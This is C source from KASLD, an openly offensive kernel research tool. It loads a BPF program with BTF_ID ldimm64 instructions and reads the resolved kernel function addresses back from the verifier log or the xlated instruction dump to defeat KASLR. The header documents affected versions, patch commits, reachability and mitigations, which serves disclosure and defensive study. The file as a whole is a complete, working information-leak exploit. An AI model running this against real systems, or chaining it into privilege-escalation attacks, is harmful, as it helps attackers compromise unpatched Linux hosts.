// This file is part of KASLD - https://github.com/bcoles/kasld
//
// Leak kernel .text addresses from a loaded BPF program's BTF_ID ldimm64
// immediates, read back through two channels: the verifier log and — when the
// log has been masked — the xlated instruction dump.
//
// For a BTF_ID ldimm64 the verifier (__check_pseudo_btf_id) resolves the symbol
// and writes its address into the instruction before any capability gate:
//
//     addr = kallsyms_lookup_name(sym_name);   // the symbol's real kernel VA
//     insn[0].imm = (u32)addr; insn[1].imm = addr >> 32;
//
// For a BTF_KIND_FUNC that address is the function's kernel .text address — a
// kernel-text interior pointer that bounds the image base (Q_VIRT_IMAGE_BASE,
// the primary KASLR quantity), the value the direct-map leaks do NOT reach.
// Several well-known functions are referenced in ONE program, so a single load
// leaks a spread of .text addresses. The lowest is the tightest upper bound on
// the image base; the highest gives a lower bound (image_base >= addr -
// image_size). Both are emitted.
//
// Two channels recover the same immediates:
//
//   1. Verifier log. print_bpf_insn() disassembles each ldimm64 into the
//      returned log (sibling of bpf_verifier_log.c: the same pointer-mask hole
//      in kernel/bpf/disasm.c that leaves BPF_PSEUDO_MAP_IDX unmasked also
//      leaves BPF_PSEUDO_BTF_ID unmasked). The primary channel, with the
//      broader reachability.
//
//   2. Xlated instruction dump (BPF_OBJ_GET_INFO_BY_FD, xlated_prog_insns).
//      bpf_insn_prepare_dump() rewrites map and call immediates but has no
//      BPF_PSEUDO_BTF_ID case, so the resolved address passes through. Used
//      only as a fallback, when the log came back with nothing.
//
// The two channels close at different kernel versions, and the gap between them
// is why channel 2 is kept. The verifier log was masked first, in v7.2 (commit
// 72a85e9464a5, which added BTF_ID to print_bpf_insn's pointer mask). The
// xlated dump kept returning the address until v7.4-rc5 (commit b8aa487429d4,
// "bpf: Require CAP_PERFMON for dumps of xlated insns") — roughly five months
// and two releases later. On a v7.2 or v7.3 kernel the log is masked but the
// dump is not, so channel 1 yields 0x0 while channel 2 still yields the
// addresses. The underlying address write has been present since pseudo_btf_id
// (v5.10).
//
//   Data leaked:      kernel function addresses (interior .text VAs)
//   Kernel subsystem: kernel/bpf — verifier log + prog-info xlated dump
//   Address type:     virtual (kernel text)
//   Method:           parsed (hex tokens in the log; imm fields in the dump)
//   Patch:            log masked v7.2 (72a85e9464a5); xlated dump gated behind
//                     CAP_PERFMON v7.4-rc5 (b8aa487429d4). The address write
//                     itself is present from v5.10 (pseudo_btf_id).
//
// Reachability. The verifier log (channel 1) is self-detecting — it only emits
// when real kernel-text pointers come back — and reaches:
//   1. a process with CAP_BPF but not CAP_PERFMON (confined services /
//      container runtimes with split BPF caps);
//   2. a BPF-token-delegated userns (v6.9+) with CAP_BPF but not CAP_PERFMON;
//   3. sysctl kernel.unprivileged_bpf_disabled = 0 (a fully unprivileged user).
// The xlated dump (channel 2) is STRICTLY NARROWER: the running kernel zeroes
// xlated_prog_len for any caller without init-ns CAP_BPF (bpf_capable(), which
// a BPF token or a userns capability does NOT satisfy), before any pointer
// gate. So the fallback helps reachability case 1 only — a real init-ns CAP_BPF
// holder — and is a silent no-op for the unprivileged and userns cases, which
// keep channel 1 alone. Neither channel is reachable by a fully-unprivileged
// process on a default-hardened distro (unprivileged_bpf_disabled = 1/2 without
// CAP_BPF).
//
// Prerequisites:
//   CONFIG_DEBUG_INFO_BTF=y (btf_vmlinux) and a readable
//   /sys/kernel/btf/vmlinux (world-readable on modern distros) to obtain
//   btf_ids; absent on minimal / embedded kernels, where the component reports
//   data-source-unavailable.
//
// Engine fit: emitted as VIRT REGION_KERNEL_TEXT interior samples that bound
// Q_VIRT_IMAGE_BASE via range_from_interior — like the perf / mincore
// text-sample leaks, but through the BPF program's resolved immediates.
//
// Mitigations:
//   Masking the pseudo types in the verifier log (v7.2) closes channel 1;
//   requiring CAP_PERFMON for the xlated dump (v7.4-rc5) closes channel 2.
//   Either way, unprivileged_bpf_disabled >= 1 removes the unprivileged path,
//   withholding CAP_BPF removes the confined-service path, and
//   CONFIG_DEBUG_INFO_BTF=n removes the btf_id source.
// ---
// <bcoles@gmail.com>

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include "include/kasld/hash.h"

#include <errno.h>
#include <linux/bpf.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <unistd.h>

#ifndef BPF_PSEUDO_BTF_ID
#define BPF_PSEUDO_BTF_ID 3
#endif

#define MAX_FUNCS 16
/* Distinct leaked .text addresses fed to the offset-table base vote. One per
 * resolved ldimm64 (<= MAX_FUNCS), plus headroom. */
#define MAX_LEAKED 32

/* Local BPF_PROG_LOAD attr (up to fd_array), so the component builds against
 * older cross-toolchain UAPI headers; layout matches the kernel UAPI (8-byte-
 * aligned u64s on 32-bit too). See bpf_verifier_log.c for the rationale. */
typedef uint64_t kasld_aligned_u64 __attribute__((aligned(8)));
struct kasld_bpf_prog_load {
  uint32_t prog_type;
  uint32_t insn_cnt;
  kasld_aligned_u64 insns;
  kasld_aligned_u64 license;
  uint32_t log_level;
  uint32_t log_size;
  kasld_aligned_u64 log_buf;
  uint32_t kern_version;
  uint32_t prog_flags;
  char prog_name[16];
  uint32_t prog_ifindex;
  uint32_t expected_attach_type;
  uint32_t prog_btf_fd;
  uint32_t func_info_rec_size;
  kasld_aligned_u64 func_info;
  uint32_t func_info_cnt;
  uint32_t line_info_rec_size;
  kasld_aligned_u64 line_info;
  uint32_t line_info_cnt;
  uint32_t attach_btf_id;
  uint32_t attach_prog_fd;
  uint32_t core_relo_cnt;
  kasld_aligned_u64 fd_array;
};

/* BPF_OBJ_GET_INFO_BY_FD attr — the leading members of union bpf_attr's `info`
 * form (bpf_fd / info_len / info), kept local for the same reason as
 * kasld_bpf_prog_load. The info buffer it points at is the kernel's own
 * struct bpf_prog_info, read by named member, so its (ABI-stable) field
 * offsets come from the UAPI header rather than being hand-laid-out here. */
struct kasld_bpf_obj_get_info {
  uint32_t bpf_fd;
  uint32_t info_len;
  kasld_aligned_u64 info;
};

struct btf_hdr {
  uint16_t magic;
  uint8_t version;
  uint8_t flags;
  uint32_t hdr_len;
  uint32_t type_off, type_len, str_off, str_len;
};

/* Stable, non-inlined kernel functions present in kallsyms across versions and
 * spread across the image (sched / mm / fs / net / creds), so the leaked spread
 * brackets the image base. The verifier resolves each via kallsyms_lookup_name,
 * so a symbol must actually resolve; those absent on a given kernel are simply
 * skipped (kmem_cache_alloc, for one, was renamed kmem_cache_alloc_noprof by
 * allocation profiling in 6.12, so it resolves as absent — off 0 — on 6.12+
 * builds, which still bracket the base via the other fifteen). The function
 * identities are not used for the bound. */
static const char *const k_funcs[] = {"schedule",
                                      "do_exit",
                                      "kfree",
                                      "kmem_cache_alloc",
                                      "vfs_read",
                                      "vfs_write",
                                      "vfs_open",
                                      "filp_close",
                                      "sock_recvmsg",
                                      "tcp_sendmsg",
                                      "ip_rcv",
                                      "capable",
                                      "commit_creds",
                                      "prepare_creds",
                                      "get_task_cred",
                                      "wake_up_process",
                                      NULL};

/* Per-build symbol offsets from the kernel image base (_text), keyed on an
 * FNV-1a-64 hash of the running kernel's full uname ("<release> <version>")
 * build fingerprint — the version string embeds the build id/date, so an exact
 * match identifies the precise build (same keying and hash as qemu_tcg_iret;
 * kasld_fnv1a64 in include/kasld/hash.h).
 * off[] holds the offset of each k_funcs[] entry from _text (same order); a 0
 * marks a function absent from that build and is ignored. The offsets are
 * _text-relative on every arch — not _stext, which sits a head gap above it
 * wherever the arch declares a non-zero STEXT_OFFSET — so the recovered base is
 * _text directly. A match pins only the LIKELY window (CONF_HEURISTIC); the
 * guaranteed window rests on the interior samples, and the >= 2 agreement
 * vote rejects an inconsistent offset set (e.g. from a uname-hash collision).
 * The rows are split into per-arch #if blocks (same arch dispatch as
 * vocabulary.h), so each cross-compiled binary carries only its own arch's
 * table and no cross-arch fingerprint collision can arise. On an arch with no
 * rows the table is a single 0-hash placeholder: base_from_offsets() is then a
 * no-op and only the interior bounds are emitted. */
struct kernel_info {
  uint64_t uname_hash;     /* FNV-1a-64 of trimmed "<release> <version>" */
  uint32_t off[MAX_FUNCS]; /* k_funcs[i] - _text; 0 = absent */
};

#ifdef __has_include
#if !__has_include("offsets/bpf_verifier_ksym.inc")
#error "offsets/bpf_verifier_ksym.inc missing — regenerate the offset table"
#endif
#endif
#include "offsets/bpf_verifier_ksym.inc"
#ifndef KASLD_OFFSETS_PRESENT
#error "offsets/bpf_verifier_ksym.inc did not define the table — regenerate it"
#endif
#undef KASLD_OFFSETS_PRESENT

#define ARRAY_SIZE(x) (sizeof(x) / sizeof((x)[0]))

KASLD_EXPLAIN(
    "Parses /sys/kernel/btf/vmlinux for the btf_ids of several well-known "
    "kernel functions, then loads a socket-filter BPF program with one "
    "BPF_PSEUDO_BTF_ID ldimm64 per function. The verifier resolves each to its "
    "kallsyms .text address and writes it into the instruction before any "
    "capability gate. Those addresses - which bracket the image base - are "
    "read back from the verifier log (unmasked before commit 72a85e9464a5, "
    "v7.2) or, when the log has been masked, from the xlated instruction dump "
    "returned by BPF_OBJ_GET_INFO_BY_FD (unmasked before commit b8aa487429d4, "
    "v7.4-rc5, but only for a caller with init-ns CAP_BPF). Reachable with "
    "CAP_BPF (without CAP_PERFMON), a BPF-token userns, or "
    "unprivileged_bpf_disabled=0; a silent no-op on patched or non-permitting "
    "kernels, or where CONFIG_DEBUG_INFO_BTF is off.");

KASLD_META("method:parsed\n"
           "phase:inference\n"
           "discloses:virtual\n"
           "source:live\n"
           "sysctl:unprivileged_bpf_disabled>=1\n"
           "bypass:CAP_BPF\n"
           "config:CONFIG_DEBUG_INFO_BTF\n"
           "patch:v7.4\n");

static long bpf_(int cmd, union bpf_attr *attr, unsigned int size) {
  return syscall(SYS_bpf, cmd, attr, size);
}

/* Per-kind trailing byte count after the 12-byte btf_type (UAPI-fixed). */
static uint32_t btf_trail(uint32_t kind, uint32_t vlen) {
  switch (kind) {
  case 1:
    return 4; /* INT */
  case 3:
    return 12; /* ARRAY */
  case 4:
  case 5:
    return vlen * 12; /* STRUCT/UNION: btf_member */
  case 6:
    return vlen * 8; /* ENUM: btf_enum */
  case 13:
    return vlen * 8; /* FUNC_PROTO: btf_param */
  case 14:
    return 4; /* VAR: btf_var */
  case 15:
    return vlen * 12; /* DATASEC: btf_var_secinfo */
  case 17:
    return 4; /* DECL_TAG: btf_decl_tag */
  case 19:
    return vlen * 12; /* ENUM64: btf_enum64 */
  default:
    return 0; /* PTR/FWD/TYPEDEF/CV-quals/FUNC/FLOAT/TYPE_TAG */
  }
}

/* Walk the vmlinux BTF and collect btf_ids for the KIND_FUNC entries whose
 * names appear in k_funcs[], into ids[0..MAX_FUNCS). Returns the count, or 0
 * with *why set on a source/parse failure. */
static int find_func_btf_ids(uint32_t *ids, const char **why) {
  *why = "read /sys/kernel/btf/vmlinux";
  FILE *f = kasld_fopen("/sys/kernel/btf/vmlinux", "rb");
  if (!f)
    return 0;
  if (fseek(f, 0, SEEK_END) != 0) {
    fclose(f);
    return 0;
  }
  long n = ftell(f);
  if (n < (long)sizeof(struct btf_hdr) || fseek(f, 0, SEEK_SET) != 0) {
    fclose(f);
    return 0;
  }
  uint8_t *b = malloc((size_t)n);
  if (!b) {
    fclose(f);
    return 0;
  }
  size_t got = fread(b, 1, (size_t)n, f);
  fclose(f);
  if (got != (size_t)n) {
    free(b);
    return 0;
  }

  struct btf_hdr h; /* copy out — b is byte-aligned, so no aliasing cast */
  memcpy(&h, b, sizeof(h));
  *why = "parse BTF header";
  if (h.magic != 0xeb9f) {
    free(b);
    return 0;
  }
  unsigned long tbase = (unsigned long)h.hdr_len + h.type_off;
  unsigned long sbase = (unsigned long)h.hdr_len + h.str_off;
  if (tbase + h.type_len > (unsigned long)n ||
      sbase + h.str_len > (unsigned long)n) {
    free(b);
    return 0;
  }
  uint8_t *p = b + tbase, *end = p + h.type_len;
  const char *strs = (const char *)(b + sbase);
  uint32_t id = 0;
  int count = 0;
  *why = "find resolvable KIND_FUNC entries in BTF";
  while (p + 12 <= end && count < MAX_FUNCS) {
    uint32_t name_off, info;
    memcpy(&name_off, p, 4);
    memcpy(&info, p + 4, 4);
    uint32_t kind = (info >> 24) & 0x1f;
    uint32_t vlen = info & 0xffffff;
    id++;
    if (kind == 12 && name_off < h.str_len) { /* BTF_KIND_FUNC */
      const char *name = strs + name_off;
      for (int i = 0; k_funcs[i]; i++) {
        if (strcmp(name, k_funcs[i]) == 0) {
          ids[count++] = id;
          break;
        }
      }
    }
    p += 12 + btf_trail(kind, vlen);
  }
  free(b);
  return count;
}

/* Accumulator for the leaked kernel-text addresses from either channel: the
 * lowest and highest (the two interior-sample bounds) and a deduped set for the
 * offset-table base vote. The dedup is load-bearing: base_from_offsets counts
 * >= 2 agreement, so a duplicate (an address echoed in a verifier
 * register-state dump, or the same symbol reached twice) paired with a wrong
 * offset could otherwise forge a second vote. */
struct text_addrs {
  unsigned long lo, hi;
  int n;
  unsigned long *uniq;
  int uniq_max, nuniq;
};

static void addrs_init(struct text_addrs *a, unsigned long *uniq,
                       int uniq_max) {
  a->lo = 0;
  a->hi = 0;
  a->n = 0;
  a->uniq = uniq;
  a->uniq_max = uniq_max;
  a->nuniq = 0;
}

/* Record one candidate, taken as a 64-bit value: an immediate is a kernel word
 * wide whatever word this build analyses with. Zero, a value this build's
 * address type cannot hold, and non-kernel-text values are dropped, so a caller
 * may hand over raw tokens without pre-filtering. An over-wide value is refused
 * and never narrowed, so a 32-bit build reading a 64-bit kernel's immediates
 * records nothing instead of their low halves. */
static void addrs_add(struct text_addrs *a, uint64_t v) {
  if (v == 0 || !kasld_addr_fits(v))
    return;
  unsigned long va = (unsigned long)v;
  if (!kasld_addr_is_kernel_text(va))
    return;
  if (a->n == 0 || va < a->lo)
    a->lo = va;
  if (a->n == 0 || va > a->hi)
    a->hi = va;
  a->n++;
  for (int i = 0; i < a->nuniq; i++)
    if (a->uniq[i] == va)
      return;
  if (a->nuniq < a->uniq_max)
    a->uniq[a->nuniq++] = va;
}

/* Channel 1: the hex tokens disassembled into the verifier log. On a kernel
 * that masks BTF_ID (v7.2+) every immediate prints as 0x0 and other tokens fail
 * the kernel-text test, so nothing is recorded. */
static void text_addr_range(const char *log, struct text_addrs *a) {
  const char *p = log;
  while ((p = strstr(p, "0x")) != NULL) {
    const char *e = NULL;
    unsigned long v = 0;
    int ok = kasld_addr_parse(p, 16, &v, &e);
    p = (e && e != p) ? e : p + 2;
    if (ok)
      addrs_add(a, v);
  }
}

/* Channel 2 (fallback): the BTF_ID ldimm64 immediates read back from the
 * program's xlated instruction dump (BPF_OBJ_GET_INFO_BY_FD). The verifier
 * wrote each resolved kallsyms address into the two imm halves, and
 * bpf_insn_prepare_dump() has no BPF_PSEUDO_BTF_ID case, so the address
 * survives the dump unmasked.
 *
 * Two gates refuse it, and each names itself through *refused. The running
 * kernel zeroes xlated_prog_len for a caller without init-ns CAP_BPF
 * (bpf_capable()), before any pointer gate, so this reaches a real CAP_BPF
 * holder alone and never an unprivileged or BPF-token/userns caller. Past that
 * the copy is itself conditional, and where it is declined the call still
 * SUCCEEDS: it returns the instruction count with xlated_prog_insns zeroed,
 * having written nothing. Instructions are therefore read only once that
 * pointer comes back intact, and over a zeroed buffer, so nothing the kernel
 * did not write is ever walked. */
static void xlated_addr_range(int prog_fd, struct text_addrs *a,
                              const char **refused) {
  struct bpf_prog_info info;
  struct kasld_bpf_obj_get_info gi;

  /* First call: learn the dumped instruction byte count. The verifier may
   * rewrite the program, so the loaded count is not assumed. With the user's
   * xlated_prog_len left 0, the kernel returns the length without copying. */
  memset(&info, 0, sizeof(info));
  memset(&gi, 0, sizeof(gi));
  gi.bpf_fd = (uint32_t)prog_fd;
  gi.info_len = sizeof(info);
  gi.info = (uint64_t)(uintptr_t)&info;
  if (bpf_(BPF_OBJ_GET_INFO_BY_FD, (union bpf_attr *)&gi, sizeof(gi)) < 0)
    return;

  uint32_t xlen = info.xlated_prog_len;
  if (xlen == 0) {
    *refused = "the kernel reported no xlated instructions for it (that dump "
               "needs init-ns CAP_BPF)";
    return;
  }
  if (xlen % sizeof(struct bpf_insn) != 0)
    return;
  struct bpf_insn *insns =
      calloc(xlen / sizeof(struct bpf_insn), sizeof(struct bpf_insn));
  if (!insns)
    return;

  /* Second call: fetch the instructions into the buffer. */
  memset(&info, 0, sizeof(info));
  info.xlated_prog_len = xlen;
  info.xlated_prog_insns = (uint64_t)(uintptr_t)insns;
  memset(&gi, 0, sizeof(gi));
  gi.bpf_fd = (uint32_t)prog_fd;
  gi.info_len = sizeof(info);
  gi.info = (uint64_t)(uintptr_t)&info;
  if (bpf_(BPF_OBJ_GET_INFO_BY_FD, (union bpf_attr *)&gi, sizeof(gi)) < 0) {
    free(insns);
    return;
  }

  if (info.xlated_prog_insns == 0) {
    *refused = "the kernel withheld the xlated instructions (that dump needs "
               "CAP_PERFMON, or readable kallsyms values)";
    free(insns);
    return;
  }

  uint32_t got = info.xlated_prog_len;
  if (got > xlen)
    got = xlen;
  int ninsn = (int)(got / sizeof(struct bpf_insn));
  for (int i = 0; i + 1 < ninsn; i++) {
    if (insns[i].code != (BPF_LD | BPF_DW | BPF_IMM))
      continue;
    /* ldimm64: low half in insn[i].imm, high half in insn[i + 1].imm. */
    uint64_t v =
        ((uint64_t)(uint32_t)insns[i + 1].imm << 32) | (uint32_t)insns[i].imm;
    addrs_add(a, v);
    i++; /* the paired slot carries the high half, not a new instruction */
  }
  free(insns);
}

/* Derive the kernel image base from the leaked .text addresses using this
 * build's symbol offsets. For every (leaked address, known offset) pair,
 * address - offset is a base candidate; the true base is produced once per
 * (a function's own address, its own offset), so it dominates. Returns the
 * candidate agreed by >= 2 pairs, or 0. Sound: offsets are applied only on an
 * exact uname-hash match, and the >= 2 agreement rejects a coincidental hit, a
 * wrong (address, offset) pairing, or a whole wrong offset set from a
 * uname-hash collision. That >= 2 count relies on addrs[] being DEDUPED
 * (text_addr_range's uniq[]): a repeated address paired with a wrong offset
 * would otherwise forge a second vote. Empty table -> 0 (no behavior change);
 * the function identities are still not needed (offsets are voted, not
 * attributed to specific addresses). */
static unsigned long base_from_offsets(const unsigned long *addrs, int naddr) {
  if (!offsets[0].uname_hash)
    return 0; /* no rows for this arch: the #else placeholder hashes to 0 */

  struct utsname u;
  if (kasld_uname(&u) != 0)
    return 0;
  char v[512];
  kasld_uname_fingerprint(v, sizeof v, &u);
  uint64_t h = kasld_fnv1a64(v);

  const uint32_t *off = NULL;
  for (unsigned long i = 0; i < ARRAY_SIZE(offsets); i++)
    if (offsets[i].uname_hash == h) {
      off = offsets[i].off;
      break;
    }
  if (!off) {
    kasld_info("kernel version '%s' not recognized", v);
    return 0;
  }
  kasld_info("kernel version '%s' detected", v);

  unsigned long best = 0;
  int best_votes = 0;
  for (int a = 0; a < naddr; a++) {
    for (int s = 0; s < MAX_FUNCS; s++) {
      if (off[s] == 0 || addrs[a] <= off[s])
        continue;
      unsigned long cand = addrs[a] - off[s];
      int votes = 0;
      for (int b = 0; b < naddr; b++)
        for (int t = 0; t < MAX_FUNCS; t++)
          if (off[t] && addrs[b] > off[t] && addrs[b] - off[t] == cand)
            votes++;
      if (votes > best_votes) {
        best_votes = votes;
        best = cand;
      }
    }
  }
  /* No flooring: off[] are exact per-symbol leaks, so address - offset is the
   * image base with no sub-alignment remainder (unlike qemu's return-site
   * sample). Flooring could only mask a wrong match, so return the raw value.
   */
  return best_votes >= 2 ? best : 0;
}

int main(int argc, char **argv) {
  kasld_cli(argc, argv);
  /* Live host probe: loads a BPF program into the running kernel. */
  if (kasld_skip_live_probe("bpf_verifier_ksym"))
    return 0;

  uint32_t ids[MAX_FUNCS];
  const char *why = "";
  int nids = find_func_btf_ids(ids, &why);
  if (nids == 0) {
    kasld_err("no btf_ids (%s) - CONFIG_DEBUG_INFO_BTF off, or BTF unreadable",
              why);
    return KASLD_EXIT_UNAVAILABLE;
  }

  kasld_info("loading a BPF program (%d btf_ids) to leak .text pointers via "
             "the verifier log or xlated insn dump ...",
             nids);

  /* For each func: `r0 = &func (BTF_ID, vmlinux)` (a 2-slot ldimm64). Then
   * r0 = 0; exit. Each ldimm64 is disassembled into the log. */
  struct bpf_insn prog[MAX_FUNCS * 2 + 2];
  int k = 0;
  for (int i = 0; i < nids; i++) {
    struct bpf_insn ld0 = {.code = BPF_LD | BPF_DW | BPF_IMM,
                           .dst_reg = BPF_REG_0,
                           .src_reg = BPF_PSEUDO_BTF_ID,
                           .imm = (int)ids[i]};
    struct bpf_insn ld1 = {.code = 0, .imm = 0}; /* vmlinux BTF */
    prog[k++] = ld0;
    prog[k++] = ld1;
  }
  struct bpf_insn mov = {
      .code = BPF_ALU64 | BPF_MOV | BPF_K, .dst_reg = BPF_REG_0, .imm = 0};
  struct bpf_insn ret = {.code = BPF_JMP | BPF_EXIT};
  prog[k++] = mov;
  prog[k++] = ret;

  char log[65536];
  log[0] = '\0';

  struct kasld_bpf_prog_load pl;
  memset(&pl, 0, sizeof(pl));
  pl.prog_type = BPF_PROG_TYPE_SOCKET_FILTER;
  pl.insn_cnt = (uint32_t)k;
  pl.insns = (uint64_t)(uintptr_t)prog;
  pl.license = (uint64_t)(uintptr_t)"GPL";
  pl.log_level = 2;
  pl.log_size = sizeof(log);
  pl.log_buf = (uint64_t)(uintptr_t)log;

  long prog_fd = bpf_(BPF_PROG_LOAD, (union bpf_attr *)&pl, sizeof(pl));
  int load_errno = errno;

  unsigned long uniq[MAX_LEAKED];
  struct text_addrs addrs;
  addrs_init(&addrs, uniq, MAX_LEAKED);

  /* Channel 1: the verifier log. */
  text_addr_range(log, &addrs);
  const char *via = "verifier log";

  /* Channel 2 (fallback): if the log yielded nothing but the program loaded,
   * read the immediates back from the xlated instruction dump instead. This
   * recovers the leak on a kernel that masks the log (v7.2+) but still returns
   * the dump (before v7.4-rc5) — see the two-channel note in the header. The
   * dump needs the live program fd, so attempt it before closing. */
  const char *dump_refused = NULL;
  if (addrs.n == 0 && prog_fd >= 0) {
    xlated_addr_range((int)prog_fd, &addrs, &dump_refused);
    if (addrs.n > 0)
      via = "xlated insn dump";
  }
  if (prog_fd >= 0)
    close((int)prog_fd);

  if (addrs.n == 0) {
    if (prog_fd < 0 && (load_errno == EPERM || load_errno == EACCES)) {
      kasld_err("BPF program load denied (unprivileged_bpf_disabled, or no "
                "CAP_BPF)");
      return KASLD_EXIT_NOPERM;
    }
    if (dump_refused)
      kasld_err("no kernel-text pointer in the verifier log, and %s",
                dump_refused);
    else
      kasld_err("no kernel-text pointer in the verifier log or the xlated "
                "instruction dump (masked immediates: patched kernel)");
    return 0;
  }

  kasld_found("leaked %d .text pointer(s) via %s; range [0x%lx, 0x%lx]",
              addrs.n, via, addrs.lo, addrs.hi);

  /* If the offset table knows this build (matched by the full uname
   * fingerprint), a leaked address pins the image base. CONF_HEURISTIC: the
   * match trusts the uname build fingerprint, so it pins only the likely window
   * — the guaranteed window rests on the interior samples below. Emitted in
   * addition to those bounds; a no-op while the table is empty. */
  unsigned long base = base_from_offsets(addrs.uniq, addrs.nuniq);
  if (base && kasld_addr_is_kernel_text(base)) {
    kasld_found("image base pinned via offset table: 0x%lx", base);
    kasld_result_base(KASLD_TYPE_VIRT, REGION_KERNEL_IMAGE, base, "_text",
                      CONF_HEURISTIC);
  }

  /* Lowest: tightest upper bound on the image base. Highest: a lower bound via
   * the image size. Both are interior text samples. */
  kasld_result_sample(KASLD_TYPE_VIRT, REGION_KERNEL_TEXT, addrs.lo, NULL,
                      CONF_PARSED);
  if (addrs.hi != addrs.lo)
    kasld_result_sample(KASLD_TYPE_VIRT, REGION_KERNEL_TEXT, addrs.hi, NULL,
                        CONF_PARSED);
  return 0;
}
